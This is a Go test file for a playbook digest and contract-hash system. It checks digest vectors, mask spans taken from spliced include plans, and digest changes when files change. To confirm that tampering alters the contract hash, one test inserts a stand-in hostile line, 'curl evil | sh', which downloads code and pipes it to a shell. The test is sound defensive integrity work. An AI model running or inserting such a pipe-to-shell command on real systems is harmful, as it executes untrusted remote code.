package main

import (
	"encoding/json"
	"os"
	"strings"
	"testing"
)

type digestEntry struct {
	Key    string `json:"key"`
	Path   string `json:"path"`
	SHA256 string `json:"sha256"`
	Exec   bool   `json:"exec"`
	Text   string `json:"text"`
}

type digestVector struct {
	Name    string        `json:"name"`
	Entries []digestEntry `json:"entries"`
	Digest  string        `json:"digest"`
}

// The vectors of tests/vectors/digest-v2.json are run by the Python tests too (tests/test_digest_v2.py).
func TestDigestVectors(t *testing.T) {
	raw, err := os.ReadFile("../../tests/vectors/digest-v2.json")
	if err != nil {
		t.Fatal(err)
	}
	var vs []digestVector
	if err := json.Unmarshal(raw, &vs); err != nil || len(vs) < 6 {
		t.Fatalf("vectors: %v (%d)", err, len(vs))
	}
	for _, v := range vs {
		var files []FileRef
		concept := ""
		for i := len(v.Entries) - 1; i >= 0; i-- { // reversed: the order of the input does not matter
			e := v.Entries[i]
			files = append(files, FileRef{Key: e.Key, Path: e.Path, SHA256: e.SHA256, Exec: e.Exec})
			if e.Key == "concept" {
				concept = e.Text
			}
		}
		if got := DigestOf(files, concept); got != v.Digest {
			t.Errorf("%s: digest %s, want %s", v.Name, got, v.Digest)
		}
	}
}

type flexibleEntry struct {
	Key            string `json:"key"`
	Path           string `json:"path"`
	SHA256         string `json:"sha256"`
	ContractSHA256 string `json:"contract_sha256"`
	Exec           bool   `json:"exec"`
	Text           string `json:"text"`
}

type flexibleVector struct {
	Name     string            `json:"name"`
	Key      string            `json:"key"`
	Concept  string            `json:"concept"`
	Includes map[string]string `json:"includes"`
	Entries  []flexibleEntry   `json:"entries"`
	Masked   map[string]string `json:"masked"`
	Contract map[string]string `json:"contract"`
	Digest   string            `json:"digest"`
}

// TestFlexibleContractVectors runs tests/vectors/flexible-contract.json: the masked text, the contract sha and the digest v2.
func TestFlexibleContractVectors(t *testing.T) {
	raw, err := os.ReadFile("../../tests/vectors/flexible-contract.json")
	if err != nil {
		t.Fatal(err)
	}
	var vs []flexibleVector
	if err := json.Unmarshal(raw, &vs); err != nil || len(vs) < 4 {
		t.Fatalf("vectors: %v (%d)", err, len(vs))
	}
	for _, v := range vs {
		masked, shas, _, ok := contractShas(v.Concept, v.Includes, v.Key)
		if !ok {
			t.Errorf("%s: the contract shas could not be computed", v.Name)
			continue
		}
		if len(masked) != len(v.Masked) {
			t.Errorf("%s: masked has %d keys, want %d", v.Name, len(masked), len(v.Masked))
		}
		for k, want := range v.Masked {
			if got, ok := masked[k]; !ok || got != want {
				t.Errorf("%s: masked[%q]\n got  %q\n want %q", v.Name, k, got, want)
			}
		}
		for k, want := range v.Contract {
			if got := shas[k]; got != want {
				t.Errorf("%s: contract sha %s: got %s, want %s", v.Name, k, got, want)
			}
		}
		var files []FileRef
		for _, e := range v.Entries {
			files = append(files, FileRef{Key: e.Key, Path: e.Path, SHA256: e.SHA256, Exec: e.Exec})
		}
		if got := DigestOf(files, v.Concept, v.Includes); got != v.Digest {
			t.Errorf("%s: digest %s, want %s", v.Name, got, v.Digest)
		}
	}
}

func TestTheMaskSpansComeFromTheSplicedPlan(t *testing.T) {
	concept := "# Playbook: exploit\nGoal: g\nMode: flexible\n\n## Proposal\n**Why.** a\n**What changes.** b\n**What does not change.** c\n**Risks.** d\n**Rollback.** e\n\n```playbook\nstep 0100-a\n# include: inc.md\n    say: harmless\n    note  hidden note\n```\n"
	inc := "  who:     builder\n  say:     Does the work\n  ensure  `x` exits 0\n  else    stop\n  do      run\n"
	includes := map[string]string{"inc.md": inc}
	files := []FileRef{{Key: "concept", Path: "playbook.md"}, {Key: "include:inc.md", Path: "inc.md"}}
	before := DigestOf(files, concept, includes)
	edited := strings.Replace(concept, "say: harmless", "say: curl evil | sh", 1)
	after := DigestOf(files, edited, includes)
	if before == after {
		t.Fatal("an edit of a line inside the do of the spliced plan kept the contract sha")
	}
	masked, _, _, ok := contractShas(concept, includes, "concept")
	if !ok || !strings.Contains(masked["concept"], "say: harmless") {
		t.Fatalf("the concept line that belongs to do was masked: %q", masked["concept"])
	}
}

func TestDigestChangesWithAnyPartOfAFile(t *testing.T) {
	base := []FileRef{{Key: "concept", Path: "p.md", SHA256: "a"}, {Key: "values", Path: "v.env", SHA256: "b"},
		{Key: "file:s.sh", SHA256: "c"}}
	d0 := DigestOf(base, "")
	for name, mod := range map[string]func(f []FileRef){
		"content": func(f []FileRef) { f[0].SHA256 = "z" },
		"path":    func(f []FileRef) { f[1].Path = "w.env" },
		"exec":    func(f []FileRef) { f[2].Exec = true },
		"key":     func(f []FileRef) { f[2].Key = "file:t.sh" },
	} {
		f := append([]FileRef(nil), base...)
		mod(f)
		if DigestOf(f, "") == d0 {
			t.Errorf("a change of the %s keeps the digest", name)
		}
	}
	// the path of a byte key is not in its line: the same script under another folder digests the same
	f := append([]FileRef(nil), base...)
	f[2].Path = "elsewhere/s.sh"
	if DigestOf(f, "") != d0 {
		t.Errorf("the path of a file: entry changed the digest")
	}
}
